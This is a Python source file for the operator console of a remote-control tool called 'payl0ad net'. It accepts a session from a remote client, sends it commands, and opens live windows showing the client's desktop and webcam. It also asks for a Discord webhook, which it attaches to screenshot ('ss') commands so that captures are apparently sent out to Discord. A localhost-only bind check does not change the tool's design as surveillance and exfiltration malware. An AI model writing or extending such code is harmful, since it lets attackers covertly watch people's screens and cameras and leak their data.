"""payl0ad net — operator console (real terminal UI + live viewer windows)."""
import argparse
import ctypes
import io
import msvcrt
import os
import queue
import shutil
import socket
import sys
import threading
import time
import tkinter as tk

from PIL import Image, ImageTk

from common import (DEFAULT_PORT, T_ACK, T_CAM, T_CMD, T_SCREEN, T_TEXT,
                    now_stamp, recv_frame, send_frame)

LOGO = r"""
@   @ @   @  @@@  @   @
 @ @   @ @  @     @@  @
  @     @   @@@@  @ @ @
  @    @ @  @     @  @@
  @   @   @  @@@  @   @
""".strip("\n")

ESC = "\033["
RESET = f"{ESC}0m"
DIM = f"{ESC}90m"
CLEARLINE = "\r" + f"{ESC}[K"


def enable_vt():
    try:
        k = ctypes.windll.kernel32
        h = k.GetStdHandle(-11)
        mode = ctypes.c_uint32()
        if k.GetConsoleMode(h, ctypes.byref(mode)):
            k.SetConsoleMode(h, mode.value | 0x0004 | 0x0001)
    except Exception:
        pass


def set_title(title):
    try:
        ctypes.windll.kernel32.SetConsoleTitleW(title)
    except Exception:
        pass


class Viewer:
    """Tkinter viewer windows on their own thread (Active Desktop / Active Webcam)."""

    def __init__(self, on_user_close):
        self.on_user_close = on_user_close
        self.q = queue.Queue()
        self.root = None
        self.windows = {}  # kind -> {"win": Toplevel, "label": Label, "photo": ...}
        self.thread = threading.Thread(target=self._main, daemon=True)
        self.thread.start()

    def _main(self):
        self.root = tk.Tk()
        self.root.withdraw()
        self.root.title("payl0ad net")
        self.root.after(10, self._poll)
        self.root.mainloop()

    def post(self, item):
        self.q.put(item)

    def _poll(self):
        latest = {}
        try:
            while True:
                item = self.q.get_nowait()
                if item[0] == "open":
                    self._open(item[1])
                elif item[0] == "close":
                    self._close(item[1])
                elif item[0] == "frame":
                    latest[item[1]] = item[2]
                elif item[0] == "quit":
                    self.root.destroy()
                    return
        except queue.Empty:
            pass
        for kind, payload in latest.items():
            self._frame(kind, payload)
        self.root.after(10, self._poll)

    def _open(self, kind):
        if kind in self.windows:
            return
        title = "Active Desktop" if kind == "screen" else "Active Webcam"
        win = tk.Toplevel(self.root)
        win.title(title)
        win.geometry("640x400")
        win.configure(bg="#000000")
        win.minsize(320, 200)
        label = tk.Label(win, bg="#000000", fg="#8a8a8a", font=("Consolas", 10),
                         text="waiting for frames...")
        label.pack(fill="both", expand=True)
        entry = {"win": win, "label": label, "photo": None, "kind": kind}
        self.windows[kind] = entry

        def on_close(k=kind):
            self._close(k)
            self.on_user_close(k)

        win.protocol("WM_DELETE_WINDOW", on_close)

    def _close(self, kind):
        entry = self.windows.pop(kind, None)
        if entry is not None:
            try:
                entry["win"].destroy()
            except tk.TclError:
                pass

    def _frame(self, kind, payload):
        entry = self.windows.get(kind)
        if entry is None:
            return
        try:
            img = Image.open(io.BytesIO(payload))
            img.load()
        except Exception:
            return
        win = entry["win"]
        try:
            w = max(win.winfo_width() - 4, 160)
            h = max(win.winfo_height() - 4, 90)
        except tk.TclError:
            return
        iw, ih = img.size
        scale = min(w / iw, h / ih)
        img = img.resize((max(int(iw * scale), 1), max(int(ih * scale), 1)), Image.BILINEAR)
        entry["photo"] = ImageTk.PhotoImage(img)
        try:
            entry["label"].configure(image=entry["photo"], text="")
            entry["label"].image = entry["photo"]
        except tk.TclError:
            pass


class ServerApp:
    def __init__(self, host, port, out):
        self.host = host
        self.port = port
        self.out = out  # callable(str) -> prints into terminal
        self.client_sock = None
        self.srv = None
        self.q = queue.Queue()
        self.viewer = None
        self.listening = True
        self.prompt_redraw = None  # set by console
        self.webhook = ""

    def start(self):
        self.viewer = Viewer(self.on_viewer_closed)
        threading.Thread(target=self.accept_loop, daemon=True).start()

    def on_viewer_closed(self, kind):
        self.send("view stop" if kind == "screen" else "cam stop")

    def accept_loop(self):
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((self.host, self.port))
        srv.listen(4)
        self.srv = srv
        self.q.put(("sys", f"listening on {self.host}:{self.port}"))
        while self.listening:
            try:
                conn, addr = srv.accept()
            except OSError:
                break
            conn.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            self.client_sock = conn
            self.q.put(("sys", f"session connected: {addr[0]}:{addr[1]}"))
            threading.Thread(target=self.read_loop, args=(conn,), daemon=True).start()
        try:
            srv.close()
        except OSError:
            pass

    def read_loop(self, conn):
        while True:
            try:
                frame = recv_frame(conn)
            except OSError:
                frame = None
            if frame is None:
                break
            tag, payload = frame
            if tag == T_TEXT:
                self.q.put(("text", payload.decode("utf-8", "replace")))
            elif tag == T_SCREEN:
                self.q.put(("frame", "screen", payload))
            elif tag == T_CAM:
                self.q.put(("frame", "cam", payload))
            elif tag == T_ACK:
                self.q.put(("text", "[ss] delivered"))
        if conn is self.client_sock:
            self.q.put(("sys", "session closed"))

    def send(self, cmd):
        if self.client_sock is None:
            self.out("no session connected")
            return False
        try:
            send_frame(self.client_sock, T_CMD, cmd)
            return True
        except OSError as exc:
            self.out(f"send failed: {exc}")
            self.drop()
            return False

    def drop(self):
        try:
            if self.client_sock:
                self.client_sock.close()
        except OSError:
            pass
        self.client_sock = None

    def close_client(self):
        try:
            if self.client_sock:
                self.client_sock.shutdown(socket.SHUT_RDWR)
                self.client_sock.close()
        except OSError:
            pass
        self.client_sock = None
        if self.viewer:
            self.viewer.post(("close", "screen"))
            self.viewer.post(("close", "cam"))

    def pump(self):
        latest = {}  # kind -> newest payload; older queued frames get dropped
        try:
            while True:
                item = self.q.get_nowait()
                if item[0] == "sys":
                    self.out(f"{DIM}[{now_stamp()}] {item[1]}{RESET}")
                elif item[0] == "text":
                    self.out(f"{DIM}[{now_stamp()}]{RESET} {item[1]}")
                elif item[0] == "frame":
                    latest[item[1]] = item[2]
        except queue.Empty:
            pass
        if self.viewer:
            for kind, payload in latest.items():
                self.viewer.post(("frame", kind, payload))


class Terminal:
    def __init__(self, app):
        self.app = app
        app.out = self.print
        app.prompt_redraw = self.redraw
        self.buf = ""
        self.running = True
        self.last_pump = 0

    def ask_webhook(self):
        """Blocking boot prompt: collect the Discord webhook before the server starts."""
        sys.stdout.write("Discord webhook (blank = client default): ")
        sys.stdout.flush()
        buf = ""
        while True:
            if msvcrt.kbhit():
                ch = msvcrt.getwch()
                if ch in ("\x00", "\xe0"):
                    msvcrt.getwch()
                    continue
                if ch == "\r":
                    sys.stdout.write("\n")
                    sys.stdout.flush()
                    return buf.strip()
                if ch == "\x08":
                    if buf:
                        buf = buf[:-1]
                        sys.stdout.write("\b \b")
                        sys.stdout.flush()
                elif ch == "\x03":
                    raise KeyboardInterrupt
                elif ch.isprintable():
                    buf += ch
                    sys.stdout.write(ch)
                    sys.stdout.flush()
            time.sleep(0.01)

    def width(self):
        return shutil.get_terminal_size((100, 30)).columns

    def print(self, text):
        sys.stdout.write(CLEARLINE + text + "\n")
        self.redraw()

    def redraw(self):
        sys.stdout.write(CLEARLINE + "> " + self.buf)
        sys.stdout.flush()

    def banner(self):
        w = self.width()
        lines = ["", ]
        for line in LOGO.splitlines():
            pad = max((w - len(line)) // 2, 0)
            lines.append(" " * pad + line)
        lines.append("")
        pad = max((w - 25) // 2, 0)
        lines.append(" " * pad + "---- Remote Terminal ----")
        pad = max((w - 40) // 2, 0)
        lines.append(" " * pad + f"{DIM}Commands: start, view, cam, ss, exit{RESET}")
        lines.append("")
        sys.stdout.write("\n".join(lines) + "\n")
        sys.stdout.flush()

    def submit(self, text):
        self.print(f"> {text}")
        low = text.lower()
        if low == "clear":
            self.clear_screen()
            return
        payload = text
        if low == "ss" and getattr(self.app, "webhook", ""):
            payload = "ss " + self.app.webhook
        if not self.app.send(payload):
            return
        if self.app.viewer:
            if low == "view":
                self.app.viewer.post(("open", "screen"))
            elif low == "cam":
                self.app.viewer.post(("open", "cam"))
            elif low == "view stop":
                self.app.viewer.post(("close", "screen"))
            elif low == "cam stop":
                self.app.viewer.post(("close", "cam"))
        if low == "exit":
            self.app.close_client()

    def clear_screen(self):
        sys.stdout.write(f"{ESC}2J{ESC}H")
        self.banner()
        self.redraw()

    def poll_app(self):
        now = time.time()
        if now - self.last_pump >= 0.03:
            self.last_pump = now
            self.app.pump()

    def loop(self):
        sys.stdout.write(f"{ESC}2J{ESC}H")
        self.banner()
        self.redraw()
        while self.running:
            if msvcrt.kbhit():
                ch = msvcrt.getwch()
                if ch in ("\x00", "\xe0"):  # special key prefix: consume extended code
                    msvcrt.getwch()
                    continue
                if ch == "\r":
                    text = self.buf.strip()
                    self.buf = ""
                    if text:
                        self.submit(text)
                    else:
                        self.redraw()
                elif ch == "\x08":
                    if self.buf:
                        self.buf = self.buf[:-1]
                        sys.stdout.write("\b \b")
                        sys.stdout.flush()
                elif ch == "\x03":  # Ctrl+C
                    self.running = False
                elif ch.isprintable():
                    self.buf += ch
                    sys.stdout.write(ch)
                    sys.stdout.flush()
            self.poll_app()
            time.sleep(0.01)
        self.app.listening = False
        self.app.close_client()
        if self.app.viewer:
            self.app.viewer.post(("quit",))
        try:
            if self.app.srv:
                self.app.srv.close()
        except Exception:
            pass


def main():
    enable_vt()
    set_title("payl0ad net")
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=DEFAULT_PORT)
    args = ap.parse_args()
    if args.host.strip().lower() not in {"127.0.0.1", "localhost", "::1"}:
        print("refused: local-only build, bind host must be 127.0.0.1 / localhost / ::1")
        sys.exit(2)
    app = ServerApp(args.host, args.port, lambda _t: None)
    term = Terminal(app)
    app.out = term.print
    app.prompt_redraw = term.redraw
    if os.environ.get("PAYL0AD_SKIP_WEBHOOK_PROMPT") == "1":
        app.webhook = os.environ.get("PAYL0AD_WEBHOOK", "")
    else:
        try:
            app.webhook = term.ask_webhook()
        except KeyboardInterrupt:
            return
    app.start()
    try:
        term.loop()
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
